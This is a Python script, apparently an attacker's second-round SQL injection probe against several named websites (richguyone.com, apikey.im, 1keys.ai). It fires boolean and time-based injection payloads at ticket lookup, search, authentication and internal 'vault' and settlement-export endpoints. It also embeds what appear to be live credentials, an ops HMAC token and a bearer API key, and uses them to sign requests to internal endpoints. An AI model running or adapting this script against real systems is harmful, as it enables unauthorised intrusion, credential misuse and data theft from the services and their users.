#!/usr/bin/env python3
# SQLi probe round2 (245726): richguyone tickets origin, apikey.im search, ops hmac, 1keys direct
import json, time, subprocess, hmac, hashlib, urllib.parse

UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
OUTF='sqli245726_out.txt'
lines=[]
def w(s):
    print(s, flush=True); lines.append(s)
    try: open(OUTF,'w').write("\n".join(lines)+"\n")
    except Exception: pass

def curl(method, url, data=None, headers=None, resolve=None, timeout=30, form=False):
    cmd=['curl','-sS','-m',str(timeout),'-X',method,'-H','User-Agent: '+UA,'-w','\n__META__ %{http_code} %{time_total}']
    if resolve: cmd += ['--resolve', resolve]
    if data is not None:
        if form:
            cmd += ['--data', data]
        else:
            cmd += ['-H','Content-Type: application/json','--data-binary', json.dumps(data) if not isinstance(data,str) else data]
    for h in (headers or []): cmd += ['-H',h]
    cmd.append(url)
    t0=time.time()
    try:
        r=subprocess.run(cmd,capture_output=True,timeout=timeout+15)
        out=r.stdout.decode('utf-8','replace')
    except Exception as e:
        return -1, repr(e), time.time()-t0
    if '\n__META__ ' in out:
        body,_,meta=out.rpartition('\n__META__ ')
        p=meta.split()
        code=int(p[0]) if p and p[0].isdigit() else 0
        dt=float(p[1]) if len(p)>1 else 0.0
        return code, body.strip()[:500], dt
    return -2, out[:300], time.time()-t0

def show(tag, st, b, dt):
    w(f"[{tag}] {st} {dt:.2f}s :: {b[:400]!r}")

def opssigned(path, method='GET', body=None, timeout=40):
    TOKEN="rg_ops_live_727cc1ab2954bb50fe192fe9"
    ts=str(int(time.time()))
    sp=path.split('?')[0]
    canon=f"{method}\n{sp}\n{ts}"
    sig=hmac.new(TOKEN.encode(), canon.encode(), hashlib.sha256).hexdigest()
    hdr=['X-Ops-Token: '+TOKEN,'X-Ops-Timestamp: '+ts,'X-Ops-Signature: '+sig]
    return curl(method, 'https://richguyone.com'+path, data=body, headers=hdr, timeout=timeout)

RG='https://richguyone.com'
ORIG=['Origin: '+RG,'Referer: '+RG+'/']
w("SQLI245726 R2 START " + time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()))

# --- richguyone tickets lookup with origin ---
lk = [
 ("base", {"action":"lookup","ticketNo":"1","accessKey":"x"}),
 ("q1", {"action":"lookup","ticketNo":"' OR '1'='1' -- ","accessKey":"x"}),
 ("q2", {"action":"lookup","ticketNo":"1' OR '1'='1' -- ","accessKey":"x"}),
 ("q3", {"action":"lookup","ticketNo":"1","accessKey":"' OR '1'='1' -- "}),
 ("q4", {"action":"lookup","ticketNo":"' OR 1=1 -- ","accessKey":"x"}),
 ("q5", {"action":"lookup","ticketNo":"1' -- ","accessKey":"x"}),
 ("q6", {"action":"lookup","ticketNo":"1","accessKey":"' OR 1=1 -- "}),
]
for tag,d in lk:
    st,b,dt=curl('POST', RG+'/api/tickets/public', data=d, headers=ORIG)
    show('ticket '+tag, st,b,dt); time.sleep(0.8)

# --- apikey.im /api/v1/search ---
A='https://www.apikey.im'
SAT='sat_meEkf-q3XIDmUtvYoS535VhGy8VRLWYwOlZGcm0r50k'
st,b,dt=curl('GET', A+'/api/v1/search?q=gemini&limit=5&page=1', timeout=25); show('api_search_nopaged', st,b,dt)
for tag,q in [("base","gemini"),("quote","gemini'"),("ortrue","' OR '1'='1"),("b1","gemini' OR '1'='1' -- "),("b2","gemini' AND '1'='1' -- "),("b3","gemini' AND '1'='2' -- ")]:
    st,b,dt=curl('GET', A+'/api/v1/search?paged=true&q='+urllib.parse.quote(q,safe='')+'&limit=5&page=1', timeout=45)
    show('api_search '+tag, st,b,dt); time.sleep(0.6)
# timing
for tag,q in [("pg_sleep","x' AND (SELECT 1 FROM pg_sleep(3)) IS NOT NULL -- "),("mysql_sleep","x' AND SLEEP(3) -- ")]:
    st,b,dt=curl('GET', A+'/api/v1/search?paged=true&q='+urllib.parse.quote(q,safe='')+'&limit=5&page=1', timeout=45)
    show('api_search_'+tag, st,b,dt)
# auth variants
st,b,dt=curl('GET', A+'/api/v1/search?q=gemini&limit=5&page=1', headers=['Authorization: Bearer '+SAT], timeout=25); show('api_search_sat', st,b,dt)
st,b,dt=curl('GET', A+'/api/v1/search?paged=true&q=gemini&limit=5&page=1', headers=['Authorization: Bearer '+SAT], timeout=45); show('api_search_sat_paged', st,b,dt)

# --- richguyone ops HMAC tests ---
st,b,dt=opssigned('/api/v1/vault/channels?page=1'); show('ops_channels_p1', st,b,dt)
st,b,dt=opssigned('/api/v1/vault/jobs/exp_tqz9z6_753c996b_9f22c97f108e'); show('ops_job_valid', st,b,dt)
st,b,dt=opssigned('/api/v1/vault/jobs/exp_tqz9z6_753c996b_9f22c97f108e%27'); show('ops_job_quote', st,b,dt)
st,b,dt=opssigned('/api/v1/vault/jobs/exp_tqz9z6_753c996b_9f22c97f108e%27%20AND%20%271%27%3D%271%20--%20'); show('ops_job_true', st,b,dt)
st,b,dt=opssigned('/api/v1/settlements/raw-export?page=2&limit=5'); show('ops_raw_export_p2', st,b,dt)
st,b,dt=opssigned('/api/v1/vault/channels?page=1%20AND%201=1'); show('ops_channels_p1and', st,b,dt)

# --- 1keys direct token timing ---
K='https://1keys.ai'
for tag,tok in [("base","abcdef"),("pg","x' AND (SELECT 1 FROM pg_sleep(3)) IS NOT NULL -- "),("lite","x' AND randomblob(400000000) -- "),("or","' OR '1'='1' -- ")]:
    st,b,dt=curl('POST', K+'/api/auth/direct', data={'token':tok}, headers=['Origin: '+K,'Referer: '+K+'/'], timeout=25)
    show('1keys_direct '+tag, st,b,dt); time.sleep(1)

w("SQLI245726 DONE " + time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()))
